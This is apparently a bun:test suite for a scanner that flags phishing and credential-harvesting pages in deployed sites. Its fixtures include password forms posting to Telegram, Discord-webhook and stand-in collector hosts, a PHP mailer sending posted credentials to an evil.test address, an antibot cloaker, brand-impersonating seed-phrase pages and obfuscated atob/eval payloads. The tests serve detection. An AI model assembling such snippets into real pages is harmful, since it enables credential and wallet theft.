import { describe, expect, test } from "bun:test";
import { describeScan, FLAG_THRESHOLD, scanFingerprint, scanForPhishing } from "./content-scan.ts";
import type { DeployFiles } from "./files.ts";

const enc = new TextEncoder();
const text = (s: string) => enc.encode(s);

function filesFrom(entries: Record<string, string | Uint8Array>): DeployFiles {
  const out: Record<string, Uint8Array> = {};
  for (const [k, v] of Object.entries(entries)) {
    out[k] = typeof v === "string" ? text(v) : v;
  }
  return out;
}

describe("scanForPhishing — benign apps (never flagged)", () => {
  test("empty release and ordinary static site", () => {
    expect(scanForPhishing({})).toEqual({ flagged: false, score: 0, signals: [] });

    const scan = scanForPhishing(
      filesFrom({
        "index.html": "<!doctype html><html><title>Portfolio</title><body><h1>Hello world</h1></body></html>",
        "app.js": "console.log('ready');",
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
    expect(scan.signals).toEqual([]);
  });

  test("password field alone and relative login form do not flag", () => {
    const scan = scanForPhishing(
      filesFrom({
        "login.html": `
          <title>Acme App - Sign in</title>
          <h1>Sign in to Acme</h1>
          <form action="/login" method="POST">
            <input type="email" name="email" />
            <input type="password" name="password" />
            <button type="submit">Sign in</button>
          </form>
        `,
        "register.html": `<form action="/register"><input type='password' /></form>`,
        "reset.tsx": `const field = { type: "password" };`,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(2);
    expect(scan.score).toBeLessThan(FLAG_THRESHOLD);
    expect(scan.signals.map((s) => s.id)).toEqual(["password_input"]);
  });

  test("brand name + sign-in wording without credential fields does not flag", () => {
    const scan = scanForPhishing(
      filesFrom({
        "blog.html": `
          <title>How to spot a fake Microsoft account sign in page</title>
          <h1>Sign in to your Microsoft account safely</h1>
          <p>Never enter credentials when an email claims your PayPal account is suspended.</p>
        `,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("legitimate contact form posting to Formspree / Web3Forms / EmailJS does not flag", () => {
    const scan = scanForPhishing(
      filesFrom({
        "contact.html": `
          <form action="https://formspree.io/f/xyzwabcd" method="POST">
            <input type="email" name="email" />
            <textarea name="message"></textarea>
            <button type="submit">Send</button>
          </form>
        `,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("external form action alone does not flag", () => {
    const scan = scanForPhishing(
      filesFrom({
        "search.html": `<form action="https://search.example.com/query"><input name="q" /></form>`,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("legitimate login page with password input AND OAuth buttons ('Sign in with Google') does not flag", () => {
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `
          <!doctype html>
          <html>
            <head>
              <meta charset="utf-8" />
              <link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet" />
              <title>MySaaS - Sign in</title>
            </head>
            <body>
              <h1>Log in to MySaaS</h1>
              <form action="/api/auth/login" method="POST">
                <input type="email" name="email" />
                <input type="password" name="password" />
                <button type="submit">Log in</button>
              </form>
              <button>Sign in with Google</button>
              <button>Continue with Microsoft</button>
              <button>Log in with Facebook</button>
              <button>Sign in with your Apple ID</button>
              <button>Connect with MetaMask</button>
            </body>
          </html>
        `,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(2);
    expect(scan.signals.map((s) => s.id)).toEqual(["password_input"]);
  });

  test("legitimate PHP contact form with mail() + $_POST['email'] + $_POST['message'] does not flag", () => {
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `<form action="contact.php" method="POST"><input name="email"><textarea name="message"></textarea></form>`,
        "contact.php": `<?php mail("owner@example.com", "Contact", $_POST["email"] . "\n" . $_POST["message"]); ?>`,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("ambiguous brand words (meta tag, backups, apple pie, general ledger, loading) do not false-positive", () => {
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `
          <!doctype html>
          <html>
            <head>
              <meta charset="utf-8" />
              <title>Apple Pie &amp; General Ledger — Sign in</title>
            </head>
            <body>
              <h1>Sign in to manage backups and chasing recipes</h1>
              <form action="/login" method="POST">
                <input type="email" name="email" />
                <input type="password" name="password" />
              </form>
            </body>
          </html>
        `,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(2);
    expect(scan.signals.map((s) => s.id)).toEqual(["password_input"]);
  });

  test("inline data:image/png;base64 does not trigger obfuscated HTML", () => {
    const fakePng = "A".repeat(400);
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `
          <form action="/login">
            <img src="data:image/png;base64,${fakePng}" />
            <input type="password" />
          </form>
          <script>const x = atob("aGk=");</script>
        `,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(2);
  });
});

describe("scanForPhishing — Council round 1 false positives", () => {
  test("a login form beside a brand integration or a contact-form backend does not flag (Council round 1)", () => {
    const cases: Record<string, string>[] = [
      { "index.html": `<h1>Log in</h1><form action="/login"><input type="password"></form><p>Connect your Google Calendar</p>` },
      { "index.html": `<title>Sign in</title><form action="/login"><input type="password"></form><p>Sync to your Outlook calendar</p>` },
      { "app.js": `const f = { type: "password" }; const label = "Log in, then export to your Google Sheets";` },
      { "index.html": `<title>Google Calendar sync</title><h1>Log in</h1><form action="/login"><input type="password"></form>` },
      {
        "index.html": `<form action="/login"><input type="password"></form>
          <form action="https://formspree.io/f/abcd" method="POST"><input name="email"><textarea name="message"></textarea></form>`,
      },
      {
        "index.html": `<title>Log in</title><div id="app"></div>`,
        "app.js": `el.type = "password";`,
        "contact.js": `fetch("https://formspree.io/f/abcd", { method: "POST", body })`,
      },
    ];
    for (const files of cases) {
      const scan = scanForPhishing(filesFrom(files));
      expect({ files: Object.keys(files), flagged: scan.flagged }).toEqual({ files: Object.keys(files), flagged: false });
    }
  });

  test("a script posting a password to a form backend in the same file still flags", () => {
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `<input type="password" id="p"><script>fetch("https://formspree.io/f/x", { body: p.value })</script>`,
      }),
    );
    expect(scan.flagged).toBe(true);
    expect(scan.signals.map((s) => s.id)).toContain("exfil_endpoint");
  });
});

describe("scanForPhishing — Council round 2", () => {
  test("a heading that only mentions a brand next to sign-in wording does not flag", () => {
    const scan = scanForPhishing(
      filesFrom({ "index.html": `<h1>Log in to sync your Google Calendar</h1><form action="/login"><input type="password"></form>` }),
    );
    expect(scan.flagged).toBe(false);
  });

  test("brand-titled kits flag, including an app shell whose password field is in its script bundle", () => {
    const login = `<p>Sign in</p><form action="/login"><input type="password"></form>`;
    for (const title of ["Microsoft 365", "Wells Fargo Online", "PayPal: Summary"]) {
      const scan = scanForPhishing(filesFrom({ "index.html": `<title>${title}</title>${login}` }));
      expect({ title, flagged: scan.flagged }).toEqual({ title, flagged: true });
    }
    const shell = scanForPhishing(
      filesFrom({
        "index.html": `<title>Sign in to your Microsoft account</title><div id="root"></div><script src="/assets/index.js"></script>`,
        "assets/index.js": `const i = document.createElement("input"); i.type = "password";`,
      }),
    );
    expect(shell.flagged).toBe(true);
    expect(shell.signals.map((s) => s.id)).toEqual(["password_input", "brand_impersonation"]);

    const bareShell = scanForPhishing(
      filesFrom({
        "index.html": `<title>Microsoft 365</title><div id="root"></div><script src="/assets/index.js"></script>`,
        "assets/index.js": `i.type = "password"; label.textContent = "Sign in";`,
      }),
    );
    expect(bareShell.flagged).toBe(true);
  });

  test("an integrations page's brand headings beside a login page elsewhere in the release do not flag (Council round 3)", () => {
    const scan = scanForPhishing(
      filesFrom({
        "integrations.html": `<nav><a href="/login">Log in</a></nav><h3>Google</h3><h3>Dropbox</h3><h3>Microsoft 365</h3>`,
        "login.html": `<h1>Log in</h1><form action="/login"><input type="password"></form>`,
      }),
    );
    expect(scan.flagged).toBe(false);
  });

  test("a heading in another script that names more than the brand does not count as the brand's page", () => {
    const scan = scanForPhishing(
      filesFrom({ "index.html": `<h1>Gmail ログイン設定ツール</h1><p>Sign in</p><form action="/login"><input type="password"></form>` }),
    );
    expect(scan.signals.map((s) => s.id)).not.toContain("brand_impersonation");
  });

  test("the fingerprint names the findings without file paths", () => {
    const kit = (file: string) =>
      scanForPhishing(filesFrom({ [file]: `<input type="password"><script>fetch("https://api.telegram.org/bot1/sendMessage")</script>` }));
    expect(scanFingerprint(kit("assets/index-aaa.html"))).toBe(scanFingerprint(kit("assets/index-bbb.html")));
    expect(scanFingerprint(kit("a.html"))).toBe("exfil_endpoint:exfiltration endpoint api.telegram.org|password_input:password input");
  });
});

describe("scanForPhishing — phishing & credential-harvesting detection", () => {
  test("password field + Telegram Bot API exfiltration flags (same file and cross-file)", () => {
    const sameFile = scanForPhishing(
      filesFrom({
        "index.html": `
          <form id="f"><input type="email"><input type=password></form>
          <script>
            fetch("https://api.telegram.org/bot123456:ABC-DEF/sendMessage", { method: "POST" });
          </script>
        `,
      }),
    );
    expect(sameFile.flagged).toBe(true);
    expect(sameFile.score).toBeGreaterThanOrEqual(FLAG_THRESHOLD);
    expect(sameFile.signals.map((s) => s.id)).toContain("password_input");
    expect(sameFile.signals.map((s) => s.id)).toContain("exfil_endpoint");

    const crossFile = scanForPhishing(
      filesFrom({
        "index.html": `<div id="app"></div><script src="app.js"></script>`,
        "app.js": `const el = document.createElement("input"); el.type = "password";`,
        "send.mjs": `export const hook = "https://discord.com/api/webhooks/1234/token";`,
      }),
    );
    expect(crossFile.flagged).toBe(true);
    expect(crossFile.signals.map((s) => s.id)).toContain("password_input");
    expect(crossFile.signals.map((s) => s.id)).toContain("exfil_endpoint");
  });

  test("password field + all form-collector exfil endpoints flag", () => {
    const endpoints = [
      "https://formspree.io/f/abcd",
      "https://getform.io/f/abcd",
      "https://formsubmit.co/attacker@example.com",
      "https://submit-form.com/abcd",
      "https://usebasin.com/f/abcd",
      "https://api.web3forms.com/submit",
      "https://api.emailjs.com/api/v1.0/email/send",
      "https://script.google.com/macros/s/AKfycbx123/exec",
    ];
    for (const url of endpoints) {
      const scan = scanForPhishing(
        filesFrom({
          "index.html": `<form action="${url}" method="POST"><input type="password"></form>`,
        }),
      );
      expect(scan.flagged).toBe(true);
      expect(scan.signals.map((s) => s.id)).toContain("exfil_endpoint");
    }
  });

  test("password field + Microsoft brand impersonation flags even with relative /login action", () => {
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `
          <title>Sign in to your Microsoft account</title>
          <h1>Sign in</h1>
          <form action="/login" method="POST">
            <input type="email" name="loginfmt" />
            <input type="password" name="passwd" />
          </form>
        `,
      }),
    );
    expect(scan.flagged).toBe(true);
    expect(scan.score).toBe(5);
    expect(scan.signals.map((s) => s.id)).toEqual(["password_input", "brand_impersonation"]);
    expect(scan.signals.find((s) => s.id === "brand_impersonation")?.detail).toContain("Microsoft");
  });

  test("password field + brand impersonation + external form action flags with higher score", () => {
    const scan = scanForPhishing(
      filesFrom({
        "index.html": `
          <p>Your PayPal account has been suspended. Verify your PayPal account now.</p>
          <form action="https://evil-collector.example/grab" method="POST">
            <input type="email" name="email" />
            <input type="password" name="pass" />
          </form>
        `,
      }),
    );
    expect(scan.flagged).toBe(true);
    expect(scan.score).toBe(7);
    expect(scan.signals.map((s) => s.id)).toEqual([
      "password_input",
      "external_form_action",
      "brand_impersonation",
    ]);
  });

  test("seed phrase + textarea + exfil or MetaMask brand flags, while offline seed tool alone does not", () => {
    const offlineTool = scanForPhishing(
      filesFrom({
        "tool.html": `
          <h1>Offline BIP39 Validator</h1>
          <p>Enter your 12-word seed phrase locally:</p>
          <textarea id="seed"></textarea>
        `,
      }),
    );
    expect(offlineTool.flagged).toBe(false);
    expect(offlineTool.score).toBe(4);

    const withMetaMask = scanForPhishing(
      filesFrom({
        "index.html": `
          <title>MetaMask</title>
          <h2>Import your MetaMask wallet</h2>
          <p>Enter your Secret Recovery Phrase</p>
          <textarea name="phrase"></textarea>
        `,
      }),
    );
    expect(withMetaMask.flagged).toBe(true);
    expect(withMetaMask.signals.map((s) => s.id)).toEqual(["seed_phrase", "brand_impersonation"]);

    const withDiscord = scanForPhishing(
      filesFrom({
        "index.html": `
          <p>Enter your 12 words recovery phrase:</p>
          <input name="word1" /><input name="word2" />
          <script>fetch("https://discordapp.com/api/webhooks/1/abc")</script>
        `,
      }),
    );
    expect(withDiscord.flagged).toBe(true);
    expect(withDiscord.signals.map((s) => s.id)).toEqual(["seed_phrase", "exfil_endpoint"]);
  });

  test("payment card harvesting + brand or external action flags, while card inputs alone do not", () => {
    const cardForm = `
      <input name="card_number" autocomplete="cc-number" />
      <input name="expiry" autocomplete="cc-exp" placeholder="MM/YY" />
      <input name="cvv" autocomplete="cc-csc" />
    `;
    const standalone = scanForPhishing(filesFrom({ "pay.html": `<form action="/pay">${cardForm}</form>` }));
    expect(standalone.flagged).toBe(false);
    expect(standalone.score).toBe(3);

    const withExternal = scanForPhishing(
      filesFrom({ "pay.html": `<form action="https://steal.example/cc">${cardForm}</form>` }),
    );
    expect(withExternal.flagged).toBe(true);
    expect(withExternal.score).toBe(5);

    const withBrand = scanForPhishing(
      filesFrom({
        "pay.html": `
          <title>DHL Express Delivery</title>
          <p>Confirm your identity and verify your DHL package fee</p>
          <form action="/pay">${cardForm}</form>
        `,
      }),
    );
    expect(withBrand.flagged).toBe(true);
    expect(withBrand.signals.map((s) => s.id)).toEqual(["payment_card", "brand_impersonation"]);
  });

  test("PHP phishing kit collector (index.html + next.php) and antibot cloaker flag", () => {
    const phpKit = scanForPhishing(
      filesFrom({
        "index.html": `<form action="next.php" method="POST"><input type="email"><input type="password"></form>`,
        "next.php": `<?php $m = $_POST['u'] . ':' . $_POST['p']; mail("x@evil.test", "hit", $m); ?>`,
      }),
    );
    expect(phpKit.flagged).toBe(true);
    expect(phpKit.signals.map((s) => s.id)).toEqual(["password_input", "php_kit"]);

    const standaloneMailer = scanForPhishing(
      filesFrom({
        "grab.php": `<?php mail("x@evil.test", "creds", $_POST['email'] . $_POST['password']); ?>`,
      }),
    );
    expect(standaloneMailer.flagged).toBe(true);
    expect(standaloneMailer.signals.map((s) => s.id)).toEqual(["php_kit"]);

    const antibot = scanForPhishing(
      filesFrom({
        "antibot.php": `<?php $bannedIP = array("66.249.64.0"); if (in_array($_SERVER['REMOTE_ADDR'], $bannedIP)) die("404"); ?>`,
      }),
    );
    expect(antibot.flagged).toBe(true);
    expect(antibot.signals.map((s) => s.id)).toEqual(["php_kit"]);
  });

  test("obfuscated credential HTML with atob/eval long payload flags", () => {
    const blob = "PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg".repeat(12); // > 300 chars
    const withPassword = scanForPhishing(
      filesFrom({
        "index.html": `
          <form><input type="password" /></form>
          <script>document.write(atob("${blob}"));</script>
        `,
      }),
    );
    expect(withPassword.flagged).toBe(true);
    expect(withPassword.signals.map((s) => s.id)).toEqual(["password_input", "obfuscated_html"]);

    const withBrand = scanForPhishing(
      filesFrom({
        "index.html": `
          <title>Sign in to your Microsoft account</title>
          <script>eval(atob("${blob}"));</script>
        `,
      }),
    );
    expect(withBrand.flagged).toBe(true);
    expect(withBrand.signals.map((s) => s.id)).toEqual(["brand_impersonation", "obfuscated_html"]);

    const pctBlob = "%3C%66%6F%72%6D%3E".repeat(25); // > 300 chars
    const withUnescape = scanForPhishing(
      filesFrom({
        "index.html": `
          <form><input type="password" /></form>
          <script>document.write(unescape("${pctBlob}"));</script>
        `,
      }),
    );
    expect(withUnescape.flagged).toBe(true);
    expect(withUnescape.signals.map((s) => s.id)).toEqual(["password_input", "obfuscated_html"]);
  });
});

describe("scanForPhishing — filtering, caps & resilience", () => {
  test("ignores binary files containing NUL bytes in first 4 KiB", () => {
    const payload = text('<input type="password"><script>fetch("https://api.telegram.org/bot123/send")</script>');
    const bin = new Uint8Array(payload.byteLength + 4);
    bin.set([0x89, 0x50, 0x00, 0x47], 0);
    bin.set(payload, 4);

    const scan = scanForPhishing({ "index.html": bin });
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("skips node_modules/, .git/, vendor/, and non-scannable extensions", () => {
    const phish = `<input type="password"><script>fetch("https://api.telegram.org/bot1/sendMessage")</script>`;
    const scan = scanForPhishing(
      filesFrom({
        "node_modules/pkg/index.js": phish,
        "sub/node_modules/pkg/login.html": phish,
        ".git/hooks/index.html": phish,
        "vendor/lib/send.php": `<?php mail("a@b.c", "s", $_POST['password']); ?>`,
        "README.md": phish,
        "styles.css": phish,
        "data.json": phish,
      }),
    );
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("caps each file at 512 KiB and handles slicing mid UTF-8 codepoint safely", () => {
    const halfMeg = 512 * 1024;
    // Place a 4-byte emoji right across the 512 KiB boundary so subarray(0, 512 KiB) splits it.
    const prefix = " ".repeat(halfMeg - 2);
    const trailingPhish = `😀<input type="password"><script>fetch("https://api.telegram.org/bot1/sendMessage")</script>`;
    const huge = text(prefix + trailingPhish);
    expect(huge.byteLength).toBeGreaterThan(halfMeg);

    const scan = scanForPhishing({ "huge.html": huge });
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);

    // Payload BEFORE 512 KiB still flags even if file > 512 KiB and split mid-codepoint at the boundary.
    const leadingPhish = `<input type="password"><script>fetch("https://api.telegram.org/bot1/sendMessage")</script>`;
    const hugeLeading = text(leadingPhish + " ".repeat(halfMeg - leadingPhish.length - 2) + "😀tail");
    const scanLeading = scanForPhishing({ "huge.html": hugeLeading });
    expect(scanLeading.flagged).toBe(true);
  });

  test("enforces the 8 MiB total scan byte cap deterministically", () => {
    const chunk = new Uint8Array(512 * 1024);
    chunk.fill(0x20); // spaces
    const files: Record<string, Uint8Array> = {};
    // 16 files * 512 KiB = 8 MiB exactly.
    for (let i = 0; i < 16; i++) {
      files[`a-${String(i).padStart(2, "0")}.html`] = chunk;
    }
    files["z-phish.html"] = text(`<input type="password">https://api.telegram.org/bot1/sendMessage`);
    const scan = scanForPhishing(files);
    expect(scan.flagged).toBe(false);
    expect(scan.score).toBe(0);
  });

  test("enforces the 2,000-file scan cap deterministically", () => {
    const files: Record<string, Uint8Array> = {};
    for (let i = 0; i < 2_005; i++) {
      files[`a-${String(i).padStart(4, "0")}.js`] = text("export const x = 1;");
    }
    // Sorted last, beyond the 2,000-file cap.
    files["z-phish.html"] = text(`<input type="password">https://api.telegram.org/bot1/sendMessage`);
    const scan = scanForPhishing(files);
    expect(scan.flagged).toBe(false);
  });

  test("is deterministic regardless of input key insertion order", () => {
    const a = scanForPhishing(
      filesFrom({
        "b.js": `fetch("https://api.telegram.org/bot1/sendMessage")`,
        "a.html": `<title>Sign in to your Microsoft account</title><input type="password">`,
      }),
    );
    const b = scanForPhishing(
      filesFrom({
        "a.html": `<title>Sign in to your Microsoft account</title><input type="password">`,
        "b.js": `fetch("https://api.telegram.org/bot1/sendMessage")`,
      }),
    );
    expect(a).toEqual(b);
  });
});

describe("describeScan", () => {
  test("returns empty string for clean scan and readable single-line summary for flagged scan", () => {
    expect(describeScan(scanForPhishing({}))).toBe("");

    const scan = scanForPhishing(
      filesFrom({
        "index.html": `
          <title>Sign in to your Microsoft account</title>
          <form><input type="password"></form>
          <script>fetch("https://api.telegram.org/bot123/sendMessage")</script>
        `,
      }),
    );
    const summary = describeScan(scan);
    expect(summary).toContain("a password form posting to api.telegram.org (index.html)");
    expect(summary).toContain("brand impersonation: Microsoft (index.html)");
    expect(summary).not.toContain("\n");
  });

  test("caps very long summaries to a bounded single line", () => {
    const longPath = `${"deeply/nested/folder/".repeat(15)}index.html`;
    const scan = scanForPhishing(
      filesFrom({
        [longPath]: `
          <title>Sign in to your Microsoft account</title>
          <form action="https://very-long-suspicious-collector-domain.example.com/collect">
            <input type="password" />
            <input name="card_number" /><input name="expiry" /><input name="cvv" />
            <p>Enter your secret recovery phrase</p><textarea name="seed"></textarea>
          </form>
          <script>fetch("https://api.telegram.org/bot123/sendMessage")</script>
        `,
      }),
    );
    const summary = describeScan(scan);
    expect(summary.length).toBeLessThanOrEqual(240);
    expect(summary.endsWith("...")).toBe(true);
    expect(summary).not.toContain("\n");
  });
});
